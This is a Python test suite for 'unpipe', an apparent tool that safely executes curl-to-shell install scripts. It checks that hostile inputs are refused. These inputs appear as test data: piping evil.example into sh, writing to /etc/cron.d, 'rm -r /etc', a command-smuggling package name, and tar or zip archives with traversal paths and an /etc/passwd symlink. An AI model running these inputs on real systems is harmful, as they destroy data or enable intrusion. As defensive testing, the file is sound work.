import hashlib
import http.server
import io
import os
import stat
import tarfile
import tempfile
import threading
import unittest
import zipfile
from unittest import mock

from unpipe import actions as A
from unpipe.executor import ExecError, Executor, Options, apply_mode
from unpipe.hostinfo import HostInfo
from unpipe.interp import analyze

HOST = HostInfo(kernel="Linux", machine="x86_64", os_release={"ID": "debian"}, pkg_manager="apt",
                tools=frozenset({"curl", "tar"}))


def read(path):
    with open(path) as f:
        return f.read()


def make_tar(files: dict, strip_dir: str | None = None, extra=None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, data in files.items():
            ti = tarfile.TarInfo(f"{strip_dir}/{name}" if strip_dir else name)
            ti.size, ti.mode = len(data), 0o644
            t.addfile(ti, io.BytesIO(data))
        for ti in extra or []:
            t.addfile(ti)
    return buf.getvalue()


class Server:
    def __init__(self, routes: dict):
        routes_ = routes

        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                body = routes_.get(self.path)
                self.send_response(200 if body is not None else 404)
                self.end_headers()
                if body is not None:
                    self.wfile.write(body)

            def log_message(self, *a):
                pass

        self.httpd = http.server.HTTPServer(("127.0.0.1", 0), H)
        self.port = self.httpd.server_address[1]
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()


class ExecutorTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="up-home-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()
        self.logs = []
        self.srv = None

    def tearDown(self):
        self.env.stop()
        if self.srv:
            self.srv.close()
        import shutil
        shutil.rmtree(self.home, ignore_errors=True)

    def serve(self, routes):
        self.srv = Server(routes)
        return self.srv.port

    def run_script(self, script, **opts):
        plan = analyze(script, HOST, "test")
        ex = Executor(plan, HOST, Options(allow_insecure=True, **opts), log=self.logs.append)
        ex.execute()
        return plan

    def test_download_extract_install_end_to_end(self):
        port = self.serve({"/tool.tgz": make_tar({"tool": b"#!/bin/sh\necho hi\n", "README": b"x"}, "tool-1.0")})
        self.run_script(f'''
set -e
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
curl -fsSL "http://127.0.0.1:{port}/tool.tgz" | tar -xz --strip-components=1 -C "$tmp"
mkdir -p "$HOME/.local/bin"
install -m 755 "$tmp/tool" "$HOME/.local/bin/tool"
echo 'export PATH="$HOME/.local/bin:$PATH"' >> "$HOME/.bashrc"
''')
        dest = os.path.join(self.home, ".local/bin/tool")
        self.assertEqual(read(dest), "#!/bin/sh\necho hi\n")
        self.assertTrue(os.stat(dest).st_mode & stat.S_IXUSR)
        # shell rc is NOT modified unless asked
        self.assertFalse(os.path.exists(os.path.join(self.home, ".bashrc")))
        self.assertTrue(any("--modify-shell" in line for line in self.logs))

    def test_modify_shell_opt_in_is_idempotent(self):
        script = 'echo \'export PATH="$HOME/bin:$PATH"\' >> ~/.bashrc\n'
        self.run_script(script, modify_shell=True)
        self.run_script(script, modify_shell=True)
        self.assertEqual(read(os.path.join(self.home, ".bashrc")).count("export PATH"), 1)

    def test_checksum_pin_mismatch_aborts_and_removes_file(self):
        port = self.serve({"/x": b"payload"})
        url = f"http://127.0.0.1:{port}/x"
        with self.assertRaises(ExecError):
            self.run_script(f'curl -fsSL {url} -o "$HOME/x"\n', pins={url: "0" * 64})
        self.assertFalse(os.path.exists(os.path.join(self.home, "x")))
        self.run_script(f'curl -fsSL {url} -o "$HOME/x"\n', pins={url: hashlib.sha256(b"payload").hexdigest()})
        self.assertTrue(os.path.exists(os.path.join(self.home, "x")))

    def test_http_refused_without_flag(self):
        plan = analyze('curl -fsSL http://127.0.0.1:1/x -o "$HOME/x"\n', HOST)
        with self.assertRaises(ExecError):
            Executor(plan, HOST, Options(), log=self.logs.append).execute()

    def test_writes_outside_allowed_roots_refused(self):
        for script in ('curl -fsSL https://x.example/a -o /etc/cron.d/evil\n', 'echo hi > /usr/bin/ls\n', 'rm -r /etc\n'):
            plan = analyze(script, HOST)
            with self.assertRaises(ExecError, msg=script):
                Executor(plan, HOST, Options(allow_insecure=True), log=self.logs.append).execute()

    def test_protected_dir_not_removable(self):
        plan = analyze('rm -r -f "$HOME"\n', HOST)
        with self.assertRaises(ExecError):
            Executor(plan, HOST, Options(), log=self.logs.append).execute()
        self.assertTrue(os.path.isdir(self.home))

    def test_blocked_plans_do_nothing_at_all(self):
        marker = os.path.join(self.home, "marker")
        plan = analyze(f'touch {marker}\ncurl https://evil.example/x | sh\n', HOST)
        with self.assertRaises(ExecError) as cm:
            Executor(plan, HOST, Options(), log=self.logs.append).execute()
        self.assertIn("cannot be executed safely", str(cm.exception))
        self.assertFalse(os.path.exists(marker))

    def test_run_binary_needs_explicit_opt_in(self):
        script = 'cat > "$HOME/hello" <<EOF\n#!/bin/sh\ntouch "$HOME/ran"\nEOF\nchmod +x "$HOME/hello"\n"$HOME/hello"\n'
        plan = analyze(script, HOST)
        self.assertTrue(any(isinstance(a, A.RunBinary) for a in plan.actions))
        with self.assertRaises(ExecError):
            Executor(plan, HOST, Options(), log=self.logs.append).execute()
        self.assertFalse(os.path.exists(os.path.join(self.home, "ran")))
        Executor(plan, HOST, Options(allow_exec=True), log=self.logs.append).execute()
        self.assertTrue(os.path.exists(os.path.join(self.home, "ran")))

    def test_tar_traversal_and_links_are_neutralised(self):
        evil = tarfile.TarInfo("../../escape.txt")
        evil.size = 1
        link = tarfile.TarInfo("lnk")
        link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as t:
            t.addfile(evil, io.BytesIO(b"x"))
            t.addfile(link)
        port = self.serve({"/e.tgz": buf.getvalue()})
        with self.assertRaises(Exception):
            self.run_script(f'mkdir -p "$HOME/o"\ncurl -fsSL http://127.0.0.1:{port}/e.tgz | tar -xz -C "$HOME/o"\n')
        self.assertFalse(os.path.exists(os.path.join(os.path.dirname(self.home), "escape.txt")))
        self.assertFalse(os.path.lexists(os.path.join(self.home, "o", "lnk")))

    def test_zip_extract_and_traversal(self):
        good, bad = io.BytesIO(), io.BytesIO()
        with zipfile.ZipFile(good, "w") as z:
            z.writestr("bin/tool", "ok")
        with zipfile.ZipFile(bad, "w") as z:
            z.writestr("../evil", "no")
        port = self.serve({"/g.zip": good.getvalue(), "/b.zip": bad.getvalue()})
        self.run_script(f'mkdir -p "$HOME/z"\ncurl -fsSL http://127.0.0.1:{port}/g.zip -o "$HOME/g.zip"\nunzip -q "$HOME/g.zip" -d "$HOME/z"\n')
        self.assertEqual(read(os.path.join(self.home, "z/bin/tool")), "ok")
        with self.assertRaises(ExecError):
            self.run_script(f'curl -fsSL http://127.0.0.1:{port}/b.zip -o "$HOME/b.zip"\nunzip -q "$HOME/b.zip" -d "$HOME/z"\n')

    def test_package_manager_argv_is_built_not_shelled(self):
        from unpipe import pkgmgr
        argv = pkgmgr.build_argv("apt", ["jq", "git"], False, True, True)
        self.assertEqual(argv, ["apt-get", "install", "-y", "jq", "git"])
        with self.assertRaises(ValueError):
            pkgmgr.build_argv("apt", ["jq; rm -r /"], False, True, True)
        with self.assertRaises(ValueError):
            pkgmgr.build_argv("apt", ["--allow-unauthenticated"], False, True, True)

    def test_package_manager_must_match_host(self):
        plan = analyze("sudo pacman -S --noconfirm jq\n", HOST)
        with self.assertRaises(ExecError):
            Executor(plan, HOST, Options(dry_run=True), log=self.logs.append).execute()

    def test_chmod_modes(self):
        self.assertEqual(apply_mode(0o644, "+x"), 0o755)
        self.assertEqual(apply_mode(0o755, "go-x"), 0o744)
        self.assertEqual(apply_mode(0o600, "755"), 0o755)
        with self.assertRaises(ExecError):
            apply_mode(0o644, "u+s")


if __name__ == "__main__":
    unittest.main()
